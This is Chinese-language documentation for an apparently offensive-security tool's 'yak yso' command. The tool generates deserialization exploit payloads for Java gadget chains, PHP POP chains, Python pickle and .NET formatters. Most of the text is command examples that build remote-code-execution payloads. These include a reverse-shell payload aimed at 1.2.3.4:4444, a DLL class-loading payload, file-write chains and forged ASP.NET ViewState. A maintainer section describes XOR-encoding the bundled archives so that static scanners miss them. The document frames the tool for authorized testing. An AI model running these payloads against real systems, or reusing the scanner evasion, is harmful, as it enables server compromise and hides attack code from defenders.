# 反序列化载荷生成（yso / php / python / dotnet）

> 覆盖 Java、PHP、Python、.NET 四类反序列化载荷生成。
> 本文档对应 `common/yso`、`common/gadget/{php,pickle,dotnet}` 与 `yak yso` 子命令。
>
> 本阶段（PR #5640 工程化重构）统一了各语言 Provider 契约与 CLI 子命令，
> **Yak 脚本引擎的 `php` / `python` / `dotnet` 顶层命名空间导出暂未启用**，将在下阶段单独合入。

## 1. 快速开始

```bat
:: 不带参数：显示子命令总览 + Java 链列表
yak yso

:: 列出某语言支持的全部链/函数与参数签名
yak yso java --list
yak yso php --list
yak yso python --list
yak yso dotnet --list

:: 生成 payload：默认写 stdout；-b/--format 控制编码，-o 写文件
yak yso java   -b CommonsCollections6 raw_cmd "cmd:whoami"
yak yso php    --chain LaravelRCE1 --func system --param id -b
yak yso python --gadget CreateOSSystem --cmd id --format hex
yak yso dotnet --gadget CreateTypeConfuseDelegate --program cmd --args "/c calc" --formatter BinaryFormatter
```

### 1.1 子命令

| 子命令 | 说明 |
|---|---|
| `yak yso java` | Java gadget / 链函数 / 利用类 |
| `yak yso php` | PHP（phpggc 移植）POP 链 |
| `yak yso python` | Python pickle（别名 `pickle`） |
| `yak yso dotnet` | .NET BinaryFormatter / LOS / SOAP / JSON 与 ViewState |

### 1.2 公共输出选项（各子命令均支持）

| 选项 | 说明 |
|---|---|
| `-o, --output <file>` | 将**最终输出表示**写入文件，不再向 stdout 写 payload |
| `-b, --base64` | 等价于 `--format base64` |
| `--format raw\|base64\|hex` | 输出编码，优先级：`hex` > `base64`/`-b` > `raw` |
| `--list` | 列出当前语言的链/函数与参数签名 |

payload 数据只写 stdout（或 `-o` 文件）；日志与报错写 stderr。出错返回非 0 退出码。

### 1.3 向后兼容

旧版顶层 Java 调用仍然可用（建议把 flag 放在位置参数之前）：

```bat
yak yso -b CommonsCollections6 raw_cmd "cmd:whoami"
yak yso -o out.ser CommonsCollections2 SpringEcho "cmd:whoami,position:header"
```

旧版 `--lang php|python|pickle|dotnet` 位置参数调用作为隐藏兼容入口保留：

```bat
yak yso --lang php LaravelRCE1 system id
```

新代码建议使用子命令形式。

## 2. Java（yak yso java）

- **47 个 gadget**：CommonsCollections 1–11 / 6Lite / K1–K4、CommonsBeanutils 1/2/3（含 `_183`）、
  Jdk7u21、Jdk8u20、Spring1/2、Groovy1、ROME、Vaadin1、JBossInterceptors1、Hibernate1/2、Click1、
  BeanShell1、JSON1、JavassistWeld1、MozillaRhino1/2、URLDNS、FindClassByDNS、FindAllClassesByDNS、
  FindClassByBomb、SimplePrincipalCollection、C3P0、C3P0_LowVer、Clojure、Jython、GWT
- **13 个利用类**：RuntimeExec、ProcessImplExec、ProcessBuilderExec、Sleep、TcpReverse、TcpReverseShell、
  SpringEcho、TomcatEcho、MultiEcho、DNSLog、ModifyTomcatMaxHeaderSize、EmptyClassInTemplate、TemplateImplClassLoader
- **链函数**：`raw_cmd`、`win_cmd`、`linux_cmd`、`bcel`、`bcel_with_args`、`loadjar`、`loadjar_with_args`、
  `jndi`、`dnslog`、`httplog`、`class`、`class-dnslog`、`mozilla_defining_class_loader`、`python_code`

```bat
:: 回显
yak yso java -b CommonsCollections2 SpringEcho "cmd:whoami,position:header"
:: 反连
yak yso java -b CommonsCollections5 TcpReverseShell "host:1.2.3.4,port:4444"
:: BCEL 类加载
yak yso java -b CommonsCollections6 bcel "bcel:$$BCEL$$..."
:: Shiro
yak yso java -b SimplePrincipalCollection raw_cmd "cmd:whoami"
:: Jython（python_code 链）
yak yso java -b Jython python_code "code:import os;os.system('id')"
:: GWT：_name 默认随机，可指定
yak yso java -b GWT raw_cmd "cmd:whoami"
yak yso java -b GWT raw_cmd "cmd:whoami,name:abcd"
```

Java 链参数用 `k:v,k:v` 形式，例如 `"cmd:whoami,position:header"`。也支持
`yak yso java --gadget GWT --chain raw_cmd --params "cmd:whoami"`。

## 3. PHP（phpggc 移植，56 条链）

| 家族 | 数量 | 链名 |
|---|---|---|
| Laravel | 22 | LaravelRCE1..22 |
| Symfony | 16 | SymfonyRCE1..16 |
| Monolog | 10 | MonologRCE1..9 + MonologFW1 |
| WordPress | 2 | WordPressRCE1/2 |
| Magento2 | 2 | Magento2FD1/2 |
| Doctrine | 2 | DoctrineRCE1/2 |
| Guzzle | 2 | GuzzleRCE1 / GuzzleINFO1 |

`NewProvider().List()` 固定返回 56 项。链名查找忽略大小写与 `/`、`_`、`-`、`.` 分隔符，
因此 `Laravel/RCE1`、`laravel_rce1`、`LaravelRCE1` 等价。

参数按签名分组：

```bat
:: (function, parameter)
yak yso php --chain LaravelRCE1 --func system --param id
yak yso php Laravel/RCE1 system id
yak yso php --chain MonologRCE6 --func system --param id

:: (code)
yak yso php --chain LaravelRCE5 --code "<?php system('id');?>"
yak yso php DoctrineRCE1 "system('id')"

:: (command)
yak yso php --chain SymfonyRCE1 --cmd id

:: 文件写 / 删除（remote-path，MonologFW1 另需 data 与可选 timestamp）
yak yso php --chain Magento2FD1 --remote-path /var/www/html/x.php
yak yso php --chain MonologFW1 --remote-path /tmp/x --data hello --timestamp 1700000000
```

`MonologFW1` 与 `SymfonyRCE14` 的 `--timestamp 0`（默认）表示使用当前时间，非 0 时按指定
Unix 时间戳生成，便于复现。

PHP 的序列化原语（`Object` / `Protected` / `Private` / `Str` / `ArrayOf` / `Ref` / `RefBinding` /
`Null` / `Enum` / `Float` / `Bool` / `Int` / `Custom`）仍保留为 Go API，但本阶段不再通过
`php.*` 脚本命名空间平铺导出。

## 4. Python（pickle 协议）

> 子命令名：`python`，别名 `pickle`。

Provider 注册 6 个入口：

| 规范名 | 别名示例 | 参数 |
|---|---|---|
| `ossystem` | `os.system`、`CreateOSSystem` | `--cmd` |
| `ntsystem` | `nt.system`、`CreateNTSystem` | `--cmd` |
| `exec` | `builtins.exec`、`CreateExec` | `--code` |
| `eval` | `builtins.eval`、`CreateEval` | `--code` |
| `subprocess.popen` | `subprocess.Popen`、`CreateSubprocessPopen` | `--arg`（可重复） |
| `custom` | `call`、`customcall` | `--module`、`--attr`、`--arg`（可重复，逐字保留） |

```bat
yak yso python --gadget CreateOSSystem --cmd id
yak yso pickle --gadget CreateEval --code "__import__('os').system('id')"
yak yso python --gadget custom --module os --attr system --arg id
yak yso python --gadget CreateOSSystem --cmd id --disasm
yak yso python --gadget subprocess.popen --arg id --arg -a
```

每个 `--arg` 就是一个调用参数，不会被逗号拆分或 trim；参数本身可以包含逗号、空格或空串。

`--disasm` 会把生成结果反汇编为可读 opcode 列表（`GLOBAL` / `REDUCE` / `STOP` 等）。

低层 opcode 发射器与 `Fragment` 组合 API（`Str`、`Int`、`TupleOf`、`ListOf`、`DictOf`、
`Call`、`Method`、`Build`、`Global`、`BinUnicode` 等）仍保留为 Go API；预设函数返回
`([]byte, error)`。本阶段不再通过 `python.*` / `pickle.*` 脚本命名空间平铺导出。

## 5. .NET

Provider 注册 12 项能力，支持按能力选择 formatter：

| 能力 | 支持的 Formatter |
|---|---|
| `TypeConfuseDelegate` | BinaryFormatter, LOSFormatter |
| `TextFormattingRunProperties` | BinaryFormatter, LOSFormatter, SOAPFormatter |
| `WindowsIdentity` | BinaryFormatter, LOSFormatter, SOAPFormatter |
| `ClaimsPrincipal` | BinaryFormatter, LOSFormatter, SOAPFormatter |
| `ObjectDataProvider` | JSONFormatter |
| `DataSet` | BinaryFormatter, LOSFormatter, SOAPFormatter, SOAPFormatterWithExceptions |
| `DataSetTypeSpoof` | BinaryFormatter, LOSFormatter |
| `DataSetXMLDiffGram` | BinaryFormatter |
| `ObjectRef` | BinaryFormatter |
| `VeeamCryptoKeyInfo` | BinaryFormatter |
| `DLLReflection` | BinaryFormatter, LOSFormatter |
| `AxHostStateDLL` | BinaryFormatter, LOSFormatter |

`Create<Name>` 旧写法（如 `CreateTypeConfuseDelegate`）作为别名保留。

```bat
:: 命令执行
yak yso dotnet --gadget CreateTypeConfuseDelegate --program cmd --args "/c calc" --formatter BinaryFormatter
:: 旧版位置参数 + formatter 末位
yak yso dotnet CreateDataSet cmd "/c whoami" SOAPFormatter
:: JSON.NET
yak yso dotnet --gadget ObjectDataProvider --program cmd --args "/c calc" --formatter JSONFormatter
:: 远程 ObjRef
yak yso dotnet --gadget CreateObjectRef --url "http://example/x" --formatter BinaryFormatter
:: 从 DLL 文件生成类加载 payload
yak yso dotnet --gadget CreateDLLReflection --dll-file ./payload.dll --formatter BinaryFormatter
:: 内联 / 文件形式提供原始数据（DataSetXMLDiffGram 等）
yak yso dotnet --gadget CreateDataSetXMLDiffGram --data "inner-payload"
yak yso dotnet --gadget CreateDataSetXMLDiffGram --data-file ./inner.bin
```

### ASP.NET ViewState

提供 `--validation-key` 或 `--decryption-key` 时，会先生成内层 payload，再交给
`gadget.ViewStateWrapper` 包装：

```bat
:: 传统 machineKey MAC 模式（需要 generator）
yak yso dotnet --gadget CreateTypeConfuseDelegate --program cmd --args "/c calc" \
  --validation-key <hex> --generator <8位hex>

:: 现代 Protect 模式（需要 decryption key 与 web path）
yak yso dotnet --gadget CreateTypeConfuseDelegate --program cmd --args "/c calc" \
  --validation-key <hex> --decryption-key <hex> --web-path /default.aspx
```

可选 `--validation-alg sha256|sha1`（默认 sha256，传统 MAC 模式与 Protect 模式均生效）与
`--encryption-alg aes`。

ViewState 的 `WrapViewState` 返回值本身就是 base64 文本，因此：

- 默认 `raw` 与 `--format base64` / `-b` 都直接输出该 base64 文本并追加换行，不会二次编码；
- `--format hex` 输出该 base64 文本的 hex 表示；
- `-o` 写入的也是最终表示。

## 6. Yak 脚本 API

非 Java 载荷已合并进现有 `yso` 库，函数名直接说明反序列化类型，不再注册
`php` / `python` / `dotnet` 顶层命名空间：

```yak
// PHP serialize
b, err = yso.php("LaravelRCE1", "system", "id")

// Python pickle
b, err = yso.pickle("CreateOSSystem", "id")

// .NET（formatter 是可选位置参数，默认 BinaryFormatter）
b, err = yso.dotnet("CreateTypeConfuseDelegate", "cmd", "/c calc")
b, err = yso.dotnet("CreateDataSet", "cmd", "/c calc", "SOAPFormatter")

// PHP 可选 timestamp（0/省略表示当前时间）
b, err = yso.php("MonologFW1", "/tmp/x", "hello", 1700000000)

// 查询
names, err = yso.payloadList("php")
help, err = yso.payloadHelp("php", "MonologFW1")
```

参数顺序与 `ChainSpec.Params` 一致，由 `payloadList` / `payloadHelp` 展示；
`yso.php` / `yso.pickle` / `yso.dotnet` 均返回 `([]byte, error)`。

Go 侧当前可直接使用：

```go
p := php.NewProvider()
payload, err := p.Generate("LaravelRCE1", &gadget.Request{Func: "system", Param: "id"})

p2 := pickle.NewProvider()
payload2, err := p2.Generate("CreateOSSystem", &gadget.Request{Cmd: "id"})
ops, err := p2.(gadget.Disassembler).Disassemble(payload2)

p3 := dotnet.NewProvider()
payload3, err := p3.Generate("CreateTypeConfuseDelegate", &gadget.Request{
    Program: "cmd", ProgramArg: "/c calc", Formatter: "BinaryFormatter",
})
```

## 7. 注意事项

1. Java 的 `-b` 输出为单行 base64；`-o` 写出的是所选 `--format` 的最终表示。
2. `name:` 参数目前只对 GWT 生效（默认随机 4 字母，同时替换 class 常量池里的类名）。
3. `Myfaces1/2` 暂未开放：模板占位符位于 `TC_BLOCKDATA`，需要 yserx 支持 blockdata 收尾标记。
4. PHP/Python/.NET 的生成结果属于攻击载荷，仅限授权环境使用；禁止在本机对自身服务执行。
5. 第三方代码来源与许可证声明见 `common/gadget/NOTICE.md`（Apache-2.0）。

## 8. 资源构建（维护者）

`php` / `python`（pickle）/ `dotnet` 三类载荷的 gadget 类名、模板和标识符不再硬编码在
Go 源码中，而是打包进各包的 `static.tar.gz` 并在运行时由 `common/utils/gzip_embed`
解码。提交前归档会整体 XOR，避免 gzip magic 和明文类名被静态扫描器识别。

| 包 | 明文源目录 | 提交的归档 | XOR key |
|---|---|---|---|
| `common/gadget/dotnet` | `dotnet/static/` | `dotnet/static.tar.gz` | `yaklang-gadget-dotnet-v1` |
| `common/gadget/php` | `php/static/` | `php/static.tar.gz` | `yaklang-gadget-php-v1` |
| `common/gadget/pickle` | `pickle/static/` | `pickle/static.tar.gz` | `yaklang-gadget-pickle-v1` |

`static/` 中的明文仅供维护和审阅，不是运行时数据；真正加载的是 `static.tar.gz`。
修改模板、FQCN/标识符或 `chains.json` 后，必须重新生成归档并一并提交：

```bash
# 如果 gzip-embed 不在 PATH 中，先构建工具并注入 PATH
GZIP_EMBED=$(bash scripts/build-gzip-embed.sh)
PATH="$(dirname "$GZIP_EMBED"):$PATH" \
  go generate ./common/gadget/dotnet ./common/gadget/php ./common/gadget/pickle
```

归档与明文源必须保持一致；各包通过 `TestStaticArchiveMatchesSources` 检查 archive
是否过期，通过 `TestStaticArchiveObfuscated` 检查归档中是否残留明文特征。golden
载荷哈希（`TestGoldenPayloadHashes`）用于确认外置资源前后生成结果字节级不变。

完整的第三方代码来源、许可证与资源维护说明见 `common/gadget/NOTICE.md`。
